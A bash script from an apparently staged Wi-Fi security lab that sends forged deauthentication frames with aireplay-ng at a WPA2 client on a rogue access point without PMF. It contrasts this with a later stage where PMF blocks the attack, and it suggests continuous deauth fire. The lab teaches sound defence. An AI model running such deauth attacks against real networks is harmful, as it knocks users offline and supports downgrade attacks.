#!/usr/bin/env bash
# STAGE 4b — Gegenprobe zu Akt 3: Deauth gegen den WPA2-Client (OHNE PMF)
#
# Zeigt die FEHLENDE HAELFTE des PMF-Kontrasts:
#   - Stage 5 zeigt: Deauth gegen SAE+PMF-Client  -> prallt ab (PMF schuetzt).
#   - Diese Stage zeigt: derselbe Deauth gegen WPA2-Client OHNE PMF -> wird
#     AKZEPTIERT, der Client fliegt raus (wpa_state != COMPLETED).
#
# Voraussetzung: der Client haengt bereits per WPA2 am Rogue-AP (Kanal 6),
# d.h. STAGE 4 (Downgrade) wurde vorher erfolgreich ausgefuehrt.
#
# Kernaussage: PMF ist der Waechter gegen gefaelschte Deauths. Im Transition
# Mode schlaeft er auf der WPA2-Seite (Rogue: ieee80211w=0) -> genau dort trifft
# der Angriff.
set -euo pipefail
source "$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)/lib.sh"
need_root

banner "STAGE 4b — Counter-test: deauth against WPA2 client (no PMF) HITS"

TGT_BSSID=$(mac_in_ns "$NS_TGT" "$IF_TGT")
ROGUE_BSSID=$(mac_in_ns "$NS_ROGUE" "$IF_ROGUE")
CLI_MAC=$(mac_in_ns "$NS_CLI" "$IF_CLI")

echo "[*] Rogue AP (WPA2 only, no PMF): $ROGUE_BSSID (channel $CH_ROGUE)"
echo "[*] Client                      : $CLI_MAC"
echo

# --- Vorbedingung pruefen: Client MUSS am Rogue (WPA2) haengen ---------------
bssid_before=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" status 2>/dev/null | sed -n 's/^bssid=//p')
km_before=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" status 2>/dev/null | sed -n 's/^key_mgmt=//p')
state_before=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" status 2>/dev/null | sed -n 's/^wpa_state=//p')

echo "[*] Client state BEFORE the deauth:"
client_status
echo

if [[ "${bssid_before,,}" != "${ROGUE_BSSID,,}" || "$state_before" != "COMPLETED" ]]; then
  echo "[!] The client is NOT connected to the rogue AP."
  echo "    Expected: bssid=$ROGUE_BSSID, wpa_state=COMPLETED"
  echo "    Found   : bssid=$bssid_before, wpa_state=$state_before"
  echo
  echo "    -> Please run 'sudo ./04_downgrade.sh' first (bring the client onto WPA2),"
  echo "       then start this counter-test again."
  exit 1
fi

if [[ "$km_before" != "WPA-PSK" && "$km_before" != "WPA2-PSK" ]]; then
  echo "[!] key_mgmt=$km_before (expected WPA-PSK/WPA2-PSK). The client does not seem connected via WPA2."
  echo "    -> Run the downgrade (stage 4) first."
  exit 1
fi

echo "[+] Precondition ok: client is connected via WPA2 at the rogue (key_mgmt=$km_before)."
echo

# --- Kontroll-Check: der Monitor muss auf Kanal 6 (Rogue) stehen ------------
mon_ch=$(ip netns exec "$NS_ATK" iw dev "$IF_MON2" info 2>/dev/null | sed -n 's/.*channel \([0-9]\+\).*/\1/p')
echo "[*] Monitor $IF_MON2 is on channel: ${mon_ch:-unknown} (expected $CH_ROGUE)."
if [[ "${mon_ch:-}" != "$CH_ROGUE" ]]; then
  echo "[!] $IF_MON2 is not on channel $CH_ROGUE. Setting channel ..."
  ip netns exec "$NS_ATK" iw dev "$IF_MON2" set channel "$CH_ROGUE" 2>/dev/null || true
fi
echo

# --- Der eigentliche Angriff: gefaelschte Deauths ueber Kanal 6 (wmon2) ------
# WICHTIG: ueber IF_MON2 (Kanal 6, wo der Rogue sitzt), NICHT IF_MON1 (Kanal 1).
# Der Rogue laeuft mit ieee80211w=0 -> die Deauths sind NICHT geschuetzt und
# werden vom Client akzeptiert.
echo "[*] Firing the same forged deauth frames as in Act 2 --"
echo "    this time against the WPA2 connection at the rogue (channel $CH_ROGUE) ..."
ip netns exec "$NS_ATK" aireplay-ng --deauth 10 \
    -a "$ROGUE_BSSID" -c "$CLI_MAC" \
    -D --ignore-negative-one "$IF_MON2" || true

sleep 3

# --- Zustand nachher: hat der Deauth getroffen? -----------------------------
echo
echo "[+] Client state AFTER the deauth:"
client_status
echo
bssid_after=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" status 2>/dev/null | sed -n 's/^bssid=//p')
state_after=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" status 2>/dev/null | sed -n 's/^wpa_state=//p')

echo "-----------------------------------------------------------------------------------"
if [[ "$state_after" != "COMPLETED" ]]; then
  echo "[+] DEAUTH HIT: wpa_state=$state_after (was COMPLETED)."
  echo "    The unprotected deauth was ACCEPTED -> the client was disconnected."
  echo "    => Counter-proof to Act 3: WITHOUT PMF (WPA2 side) the attack works."
elif [[ "${bssid_after,,}" != "${bssid_before,,}" ]]; then
  echo "[+] DEAUTH WORKED: the client changed BSSID"
  echo "    (was $bssid_before -> now $bssid_after)."
  echo "    The unprotected deauth triggered a re-association."
  echo "    => Counter-proof to Act 3: WITHOUT PMF the attack works."
else
  echo "[i] Client still/again COMPLETED at the same BSSID ($bssid_after)."
  echo "    Note: wpa_supplicant often re-associates VERY quickly after an accepted"
  echo "    deauth (the same SSID is still there). The hit is then only briefly visible."
  echo "    For the pcap proof what matters is that the deauth frames are on channel"
  echo "    $CH_ROGUE AND the client subsequently runs a NEW 4-way handshake (unlike"
  echo "    the SAE side, where nothing happens)."
  echo
  echo "    Tip: more deauths (e.g. --deauth 0 for continuous fire, stop with Ctrl-C)"
  echo "    show the disconnect more clearly; for the pure pcap analysis this is enough."
fi
echo "-----------------------------------------------------------------------------------"
echo

echo "    Analysis of the deauths on channel $CH_ROGUE:"
echo "      tshark -r $CAP_CH6 -Y \"wlan.fc.type_subtype==0x0c\" | wc -l"
echo
echo "    Afterwards, restore the baseline for stage 5 if needed:"
echo "      sudo ./04c_reset_dual.sh"
echo "    Continue with: sudo ./05_pmf_contrast.sh"
